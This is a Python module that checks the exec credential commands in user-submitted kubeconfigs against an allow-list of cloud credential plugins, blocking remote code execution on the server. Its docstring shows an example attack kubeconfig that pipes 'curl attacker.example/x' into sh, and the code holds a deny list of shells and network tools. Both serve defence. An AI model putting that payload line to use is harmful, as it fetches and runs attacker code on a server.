"""Which programs the server is allowed to run on a user's behalf.

**The problem this file exists for.** A kubeconfig may carry an `exec`
credential block, and the Kubernetes SDK runs that block's `command` as a
subprocess on the server — with the server's own privileges. The kubeconfig
usually arrives from a browser form, so by default the *submitter* decides
what the server executes:

    users:
    - name: u
      user:
        exec:
          command: /bin/sh
          args: ["-c", "curl attacker.example/x | sh"]

That is remote code execution, reachable from the **unauthenticated** login
endpoint. It is not a theoretical reading of the SDK: `ExecProvider.run()`
calls `subprocess.Popen(self.args, shell=False)` with `self.args` taken
straight from the kubeconfig.

**What "supported" has to mean.** The exec chain is a real product feature —
EKS, GKE, AKS and Teleport all authenticate that way, and the docs tell
operators to install the plugin on the server. The point of the feature is
that the *operator* installs `aws` and the *user* says "use the EKS cluster".
It is not "the user chooses a program for the server to run".

So the policy is the usual one for exec plugins: the operator's server
decides which binaries are eligible, and the user may only pick among them.

Two independent gates, both of which must pass:

1. **Name.** The command's basename must be a known credential plugin
   (`aws`, `gke-gcloud-auth-plugin`, `kubelogin`, …). A generic interpreter
   (`sh`, `bash`, `env`, `python`, `perl`, `curl`, `nc`, …) is never a
   credential plugin — it is a program that runs programs.
2. **Location.** A bare name is resolved against `PATH`; an absolute path
   must live under a directory the operator listed in
   `CREDENTIALS_EXEC_BIN_DIRS`. That is what makes the allow-list meaningful
   on a server where `/usr/local/bin` holds operator-installed plugins but
   `/tmp` holds whatever a previous request wrote.

**Where the parsing happens matters as much as the rule.** The command is
read from the kubeconfig with a real YAML parse, not a line scan. The old
line scan (`command:` at the start of a line) disagreed with what the SDK
would actually execute in at least four ways — a folded scalar
(`command: >-` + an indented body), an anchor/alias, a flow mapping, and the
legacy `auth-provider.config.cmd-path` block, which the SDK also executes
and which the scan never saw at all. A security check that parses its input
differently from the code that consumes it is not a check. So: one parse,
both consumers.

**The legacy `cmd-path` block is included on purpose.** It is deprecated in
kubectl, but the SDK still runs it (`_refresh_credentials_with_cmd_path`),
so it is just as executable. Leaving it out of the allow-list would be a
hole shaped exactly like the one the allow-list closes.
"""
from __future__ import annotations

import os
from pathlib import Path

from app.infrastructure.auth.plugins.base import AuthError

#: Credential plugins this console knows how to talk about. The value is the
#: product-facing name shown in the error message.
KNOWN_EXEC: dict[str, str] = {
    "aws": "AWS CLI（EKS）",
    "aws-iam-authenticator": "aws-iam-authenticator（EKS）",
    "gke-gcloud-auth-plugin": "gke-gcloud-auth-plugin（GKE）",
    "gcloud": "gcloud CLI（GKE）",
    "kubelogin": "kubelogin（AKS）",
    "oidc-login": "oidc-login（K8s OIDC）",
    "tsh": "Teleport tsh",
}

#: Where to get each one. Shown instead of a raw "command not found".
INSTALL_URL: dict[str, str] = {
    "aws": "https://aws.amazon.com/cli/",
    "aws-iam-authenticator": "https://github.com/kubernetes-sigs/aws-iam-authenticator",
    "gke-gcloud-auth-plugin": "https://cloud.google.com/kubernetes-engine/docs/how-to/cluster-access-for-kubectl#install_plugin",
    "gcloud": "https://cloud.google.com/sdk/docs/install",
    "kubelogin": "https://azure.github.io/kubelogin/",
    "oidc-login": "https://github.com/int128/kubelogin",
    "tsh": "https://goteleport.com/docs/installation/",
}

#: Programs that are never a credential plugin. A credential plugin asks the
#: cloud provider for a token; a shell runs whatever it is handed. The
#: distinction is the whole reason the allow-list exists, so the list is
#: about *kinds of program*, not about a fixed set of paths.
_GENERIC_INTERPRETERS = frozenset({
    # shells
    "sh", "bash", "zsh", "dash", "ksh", "csh", "tcsh", "fish",
    # launchers / wrappers
    "env", "xargs", "nohup", "timeout", "nice", "setsid", "stdbuf", "script",
    # scripting hosts
    "python", "python2", "python3", "perl", "ruby", "php", "node", "deno",
    "java", "go", "rustc", "lua", "tclsh", "awk", "gawk", "mawk",
    # fetchers / network tools
    "curl", "wget", "nc", "ncat", "netcat", "socat", "telnet", "ssh", "scp",
    "sftp", "ftp", "rsync",
    # text / stream editors (a shell in disguise: they evaluate programs)
    "sed", "awk", "ed", "ex", "vim", "vi", "less", "more", "patch",
    # file and privilege tools
    "cat", "head", "tail", "chmod", "chown", "cp", "mv", "rm", "ln", "install",
    "mount", "umount", "su", "sudo", "doas", "setcap", "chroot",
    # eval-ish
    "eval", "source", "exec", "trap", "printf", "echo", "sleep", "yes",
})


def _exec_commands(kubeconfig_text: str) -> list[str]:
    """Every command the SDK would execute for this kubeconfig.

    Parsed with the same YAML parser the SDK uses, and the same shape it
    looks at: `users[].user.exec.command` plus the deprecated
    `users[].user.auth-provider.config.cmd-path`.

    The SDK splits `cmd-path` on whitespace and treats the first field as the
    program — so the program is the first token, and the rest are its
    arguments. That split is reproduced here so the allow-list sees the same
    program the SDK would run.
    """
    import yaml

    try:
        doc = yaml.safe_load(kubeconfig_text)
    except Exception:  # noqa: BLE001 — an unparsable kubeconfig has no exec blocks
        return []
    if not isinstance(doc, dict):
        return []

    out: list[str] = []
    for user in doc.get("users") or []:
        if not isinstance(user, dict):
            continue
        block = user.get("user") or {}
        if not isinstance(block, dict):
            continue

        exec_block = block.get("exec")
        if isinstance(exec_block, dict):
            command = exec_block.get("command")
            if isinstance(command, str) and command.strip():
                out.append(command.strip())

        # The legacy gcp `auth-provider` block. Deprecated in kubectl, still
        # executed by the SDK.
        provider = block.get("auth-provider")
        if isinstance(provider, dict):
            config = provider.get("config")
            if isinstance(config, dict):
                cmd_path = config.get("cmd-path")
                if isinstance(cmd_path, str) and cmd_path.strip():
                    out.append(cmd_path.strip().split()[0])
    return out


def _allowed_bin_dirs() -> tuple[Path, ...]:
    """The directories an absolute exec command may live in.

    Empty when the operator configured nothing: a bare name is then resolved
    against `PATH` by the SDK, and an absolute path is refused outright —
    because "anywhere on the filesystem" is not an allow-list.
    """
    from app.infrastructure.config.settings import get_settings

    raw = get_settings().credentials_exec_bin_dir_list
    out: list[Path] = []
    for entry in raw:
        p = Path(entry).expanduser()
        try:
            out.append(p.resolve())
        except OSError:
            continue
    return tuple(out)


def _is_under(path: Path, parent: Path) -> bool:
    """Whether `path` is `parent` or sits below it.

    `Path.is_relative_to` would do this, but it resolves neither side — so
    a symlink pointing out of the directory would pass. The comparison is
    done on the resolved path on both sides.
    """
    try:
        resolved = path.resolve()
    except OSError:
        return False
    return resolved == parent or parent in resolved.parents


def _check_allowed_command(cmd: str) -> None:
    """Raise unless `cmd` is an eligible credential plugin.

    The checks run in the order that produces the most useful message:
    an interpreter is refused as such (it can never be a credential plugin),
    then the name is checked against the known plugins, then the location.
    """
    base = os.path.basename(cmd)

    if base.lower() in _GENERIC_INTERPRETERS:
        raise AuthError(
            "invalid_credentials",
            f"exec 插件 {base} 不是凭证插件，服务端不执行它。"
            "kubeconfig 里的 exec 只能指向已安装的云厂商认证插件"
            "（aws / gke-gcloud-auth-plugin / kubelogin 等）。",
        )

    if base not in KNOWN_EXEC:
        raise AuthError(
            "invalid_credentials",
            f"exec 插件 {base} 不在允许列表内。"
            "允许的是：" + "、".join(sorted(KNOWN_EXEC)) + "。",
        )

    if os.path.isabs(cmd):
        # An absolute path bypasses `PATH`, so it has to be inside a
        # directory the operator opened up.
        dirs = _allowed_bin_dirs()
        if not dirs:
            raise AuthError(
                "invalid_credentials",
                f"exec 插件 {base} 用了绝对路径 {cmd}，但服务端没有配置"
                "CREDENTIALS_EXEC_BIN_DIRS。请改用插件名（服务端从 PATH 找），"
                "或由运维把插件装进允许的目录。",
            )
        path = Path(cmd)
        if not any(_is_under(path, d) for d in dirs):
            raise AuthError(
                "invalid_credentials",
                f"exec 插件路径不在允许的目录内：{cmd}。"
                "允许的目录：" + "、".join(str(d) for d in dirs) + "。",
            )


def _check_relative_command(cmd: str) -> None:
    """Refuse a relative command path, and check the name of a bare one.

    Two different things, and the order matters:

    * A path with a separator (`./bin/plugin`, `bin/plugin`) — the SDK runs
      the plugin with the kubeconfig's own directory as its working
      directory, so a relative path resolves against a directory the request
      controls. Refused outright, and the message says why: use an absolute
      path.
    * A bare name (`aws`) — resolved against the server's PATH. That is the
      intended way to name a plugin, so it passes the **allow-list** and
      then the PATH lookup decides whether it is installed.
    """
    from shutil import which

    if os.sep in cmd:
        raise AuthError(
            "invalid_credentials",
            f"exec 插件命令要用绝对路径（SDK 以 kubeconfig 目录为工作目录）：{cmd}",
        )

    # A bare name still has to be an eligible plugin: `sh` is on PATH too.
    _check_allowed_command(cmd)

    if which(cmd):
        return
    base = os.path.basename(cmd)
    name = KNOWN_EXEC.get(base, base)
    url = INSTALL_URL.get(base)
    raise AuthError(
        "invalid_credentials",
        f"服务端找不到 exec 插件 {base}（{name}）。"
        + (f"请先安装：{url}" if url else "请先安装后再登录。"),
    )


def check_exec_prereqs(kubeconfig_text: str) -> None:
    """Raise a human-actionable AuthError when an exec plugin is unusable.

    Four things can be wrong, and the message says which:

    - the command is not an eligible credential plugin (allow-list),
    - it is a relative path the SDK would resolve against the wrong directory,
    - it is a bare name the server cannot find (missing install),
    - it is an absolute path outside the operator's directories.

    The order matters: the allow-list is checked first, so a caller who
    aimed at `/bin/sh` is told *that* is not allowed — not that `/bin/sh`
    happens to be missing. A relative path is refused before the PATH
    lookup, because the SDK's working directory is the kubeconfig's own
    directory (see `_refresh_credentials_with_cmd_path` and the exec
    provider): a relative path there points somewhere the request controls.
    """
    for cmd in _exec_commands(kubeconfig_text):
        # A relative path first: the SDK runs the plugin with the
        # kubeconfig's own directory as its working directory, so a relative
        # path resolves against a directory the request controls. That is
        # refused whatever the plugin is called — and saying so is more
        # useful than "that name is not on the allow-list" when the real
        # problem is the path.
        if not os.path.isabs(cmd):
            _check_relative_command(cmd)
            continue

        # The allow-list: an ineligible program is refused whatever else is
        # true of it.
        _check_allowed_command(cmd)

        if not os.path.exists(cmd):
            raise AuthError(
                "invalid_credentials",
                f"exec 插件路径不存在：{cmd}",
            )
        # exists-but-not-executable is a different fact from missing, and the
        # SDK would fail with a bare PermissionError naming the path.
        if not os.access(cmd, os.X_OK):
            raise AuthError(
                "invalid_credentials",
                f"exec 插件不可执行（缺少执行权限）：{cmd}",
            )
